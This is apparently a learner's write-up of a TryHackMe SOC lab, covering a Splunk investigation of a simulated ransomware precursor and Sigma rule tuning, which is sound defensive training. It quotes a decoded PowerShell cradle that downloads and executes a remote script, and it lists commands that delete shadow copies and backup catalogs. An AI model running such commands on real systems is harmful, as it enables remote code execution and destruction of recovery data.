# Critical Condition – SOC Investigation & Detection Engineering

## Project Overview

This project documents a practical SOC investigation conducted through the TryHackMe **Critical Condition** lab.

The scenario simulates a ransomware precursor attack against Cedar Hollow Health Network (CHHN), attributed to the WARD SPIDER eCrime group.

The investigation focused on analyzing security events in Splunk Enterprise, reconstructing the attack chain, identifying detection gaps and improving Sigma rules through a Detection-as-Code (DaC) workflow.

The objective was to understand attacker behavior, investigate suspicious activity and develop more effective security detections.

---

## 1. Initial Access – VPN Appliance (PR #1)

The investigation started with suspicious activity on `VPN-GW01`.

Using Splunk, I analyzed Sysmon Process Creation events and identified PowerShell execution spawned by:

`C:\Program Files\NetGate\NetGateWorker.exe`

The suspicious command contained:

- `-nop`: No PowerShell profile.
- `-w hidden`: Hidden execution window.
- `-enc`: Encoded PowerShell command.
- `Net.WebClient`: Remote script retrieval.

After decoding the Base64 command with CyberChef, I identified the following instruction:

`IEX (New-Object Net.WebClient).DownloadString('http://192.168.99.15/st2.ps1')`

This investigation helped me understand how a compromised VPN appliance can be abused to execute remote commands.

I subsequently modified the Sigma detection rule to identify suspicious child processes spawned by the NetGate appliance.

**Result:** All four PR #1 pipeline checks passed.

![VPN Investigation](splunk-vpn-powershell.png)

![PR1 Validation](pr1-validation.png)

---

## 2. Credential Access – DCSync (PR #2)

The second investigation focused on suspicious Active Directory replication activity.

I analyzed Windows Security Event ID `4662` on `DC-CHHN01` and identified the account:

`CHHN\svc_netgate`

The event contained:

- Access Mask: `0x100`
- Object: `DC=chhn,DC=local`
- DS-Replication-Get-Changes
- DS-Replication-Get-Changes-All

These indicators were consistent with a DCSync attack, where an account abuses directory replication permissions to retrieve domain credential information.

I reviewed and modified the Sigma detection rule to identify suspicious replication activity while excluding specified legitimate service accounts.

**Result:** All four PR #2 pipeline checks passed. The detection was successfully merged.

![DCSync Investigation](splunk-dcsync-event.png)

![PR2 Detection](pr2-merged.png)

---

## 3. Lateral Movement – SMBExec (PR #3)

The next investigation focused on lateral movement towards the backup infrastructure.

Using Splunk, I searched for Windows Event ID `7045`, which records service installation events.

I identified a suspicious service:

- Computer: `BKP-CHHN01`
- Service Name: `TVXR8F3K`
- Service Account: `LocalSystem`
- Event ID: `7045`

The service command line contained several suspicious characteristics:

- `cmd.exe /Q /c`
- `ADMIN$` administrative share reference
- Temporary `execute.bat` script
- Command execution followed by script deletion

These indicators were consistent with Impacket-style SMBExec remote service execution.

I used these findings to develop and tune the Sigma detection rule in PR #3, focusing on service creation, command wrappers, administrative shares and temporary scripts.

![SMBExec Investigation](splunk-smbexec-service.png)

---

## 4. Defense Evasion – Inhibit System Recovery (PR #4)

According to the incident report, the attacker continued by disabling recovery mechanisms on the backup server.

The identified commands included:

- `vssadmin delete shadows`
- `wmic shadowcopy delete`
- `wbadmin delete catalog`
- `bcdedit /set recoveryenabled no`

These actions are associated with MITRE ATT&CK **T1490 – Inhibit System Recovery**.

This phase demonstrated why backup infrastructure is a critical target during ransomware attacks and why monitoring recovery-related commands is important.

---

## 5. Mass Deployment Staging (PR #5)

The final stage involved preparing remote service execution across multiple domain systems.

The incident report identified a suspicious service:

- Service Name: `svchost32`
- Service Path: `C:\Windows\Temp\svchost.exe`
- Event ID: `7045`

The same service and payload path appeared across multiple hosts, suggesting automated deployment rather than isolated activity.

The attack was interrupted before the ransomware payload was executed.

---

## Tools & Technologies

| Category | Technology |
|---|---|
| SIEM | Splunk Enterprise |
| Query Language | SPL |
| Detection Rules | Sigma |
| Detection Engineering | Detection-as-Code |
| Threat Framework | MITRE ATT&CK |
| Log Sources | Windows Security Events, Sysmon |
| Investigation | Event Analysis, IOC Identification, Timeline Reconstruction |
| Validation | Sigma Checks, Environment Validation, Red Team Tests |

## Key Skills & Learning Outcomes

- Investigating suspicious activity through Splunk searches.
- Analyzing Windows Event IDs 1, 4662 and 7045.
- Decoding and understanding suspicious PowerShell commands.
- Identifying Active Directory DCSync behavior.
- Recognizing SMBExec remote service execution patterns.
- Developing and tuning Sigma detection rules.
- Understanding false positives and legitimate service account exclusions.
- Mapping attacker behavior to MITRE ATT&CK.
- Working with pull requests and automated Detection-as-Code pipelines.
- Understanding the importance of validating detections before deployment.

## Project Status

**In Progress**

- PR #1: Completed and validated.
- PR #2: Completed, validated and merged.
- PR #3: Detection development in progress.
- PR #4: Pending.
- PR #5: Pending.

## Conclusion

This project provided practical experience in SOC investigation and Detection Engineering.

It demonstrated that effective security monitoring requires more than searching for isolated indicators: it requires understanding attacker techniques, correlating events across different systems and developing detection logic that can distinguish malicious behavior from legitimate activity.

The project also introduced me to a structured Detection-as-Code workflow, where Sigma rules are reviewed, tested and validated before deployment.
